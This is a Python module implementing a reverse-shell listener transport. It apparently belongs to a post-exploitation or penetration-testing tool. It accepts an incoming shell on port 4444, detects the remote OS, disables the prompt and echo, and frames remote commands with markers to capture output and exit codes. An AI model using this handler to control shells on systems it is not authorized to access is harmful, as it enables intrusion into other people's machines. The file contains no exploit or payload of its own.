"""TCP reverse-shell handler with marker-framed exec (exit code on end marker)."""
import re
import select
import socket
import time
import uuid

from .base import (Transport, ExecResult, TransportError, TransportTimeout,
                   ConnectionLost, interactive_pipe)


class ReverseShellTransport(Transport):
    def __init__(self, bind="0.0.0.0", port=4444):
        self.bind, self.port = bind, int(port)
        self.sock = None
        self.buf = b""
        n = uuid.uuid4().hex[:12]
        self.S = f"__UPROOT_S_{n}__"
        self.E = f"__UPROOT_E_{n}__"
        self.H = f"__UPROOT_H_{n}__"
        self.label = f"reverse-shell listener {bind}:{port}"

    def connect(self):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((self.bind, self.port))
        srv.listen(1)
        try:
            while True:
                r, _, _ = select.select([srv], [], [], 0.5)
                if r:
                    self.sock, self.peer = srv.accept()
                    break
        finally:
            srv.close()
        self.buf = b""
        self._drain(0.5)
        self._sendline(f"echo {self.H}")
        for line in self._lines(10):
            if line.strip() == self.H:
                break
        else:
            raise TransportError("peer connected but is not responding as a shell")
        try:
            probe = self.exec("uname -s 2>/dev/null || ver", 8).output.lower()
            if "linux" in probe or "darwin" in probe:
                self.os_type = "linux"
            elif "windows" in probe:
                self.os_type = "windows"
        except TransportError:
            pass
        if self.os_type != "windows":
            try:
                self.exec("export PS1='' PROMPT_COMMAND='' TERM=dumb; "
                          "stty -echo 2>/dev/null", 5)
            except TransportError:
                pass

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            finally:
                self.sock = None

    def _sendline(self, s):
        if not self.sock:
            raise ConnectionLost("no shell connection")
        self.sock.sendall((s + "\n").encode())

    def _lines(self, timeout):
        deadline = time.time() + timeout
        while True:
            while b"\n" in self.buf:
                line, self.buf = self.buf.split(b"\n", 1)
                yield line.decode(errors="replace").rstrip("\r")
            remaining = deadline - time.time()
            if remaining <= 0:
                raise TransportTimeout(f"no data for {timeout}s")
            r, _, _ = select.select([self.sock], [], [], min(remaining, 0.5))
            if r:
                data = self.sock.recv(65536)
                if not data:
                    raise ConnectionLost("shell connection closed by peer")
                self.buf += data

    def _drain(self, seconds):
        end = time.time() + seconds
        while time.time() < end:
            r, _, _ = select.select([self.sock], [], [], 0.1)
            if r:
                data = self.sock.recv(65536)
                if not data:
                    raise ConnectionLost("shell connection closed by peer")
                self.buf += data
        self.buf = b""

    def _resync(self):
        try:
            self._sendline(f"echo {self.S}; echo {self.E}:0")
            for line in self._lines(3):
                if re.fullmatch(rf"{re.escape(self.E)}:-?\d+", line.strip()):
                    return
        except TransportError:
            pass

    def exec(self, cmd, timeout=60):
        cmd = cmd.strip()
        if self.os_type == "windows":
            wrapped = (f'cmd /v:on /c "echo {self.S} & ({cmd}) 2>&1 '
                       f'& echo {self.E}:!ERRORLEVEL!"')
        else:
            wrapped = f"echo {self.S}; ( {cmd} ) 2>&1; echo {self.E}:$?"
        self._sendline(wrapped)
        out, collecting = [], False
        try:
            for line in self._lines(timeout):
                m = re.fullmatch(rf"{re.escape(self.E)}:(-?\d+)", line.strip())
                if m:
                    return ExecResult("\n".join(out), int(m.group(1)))
                if collecting:
                    out.append(line)
                elif line.strip() == self.S:
                    collecting = True
        except TransportTimeout:
            self._resync()
            raise
        raise TransportTimeout("marker never seen")

    def interactive(self):
        if not self.sock:
            raise ConnectionLost("no shell connection")
        interactive_pipe(self.sock, self.sock.sendall, self.sock.recv)
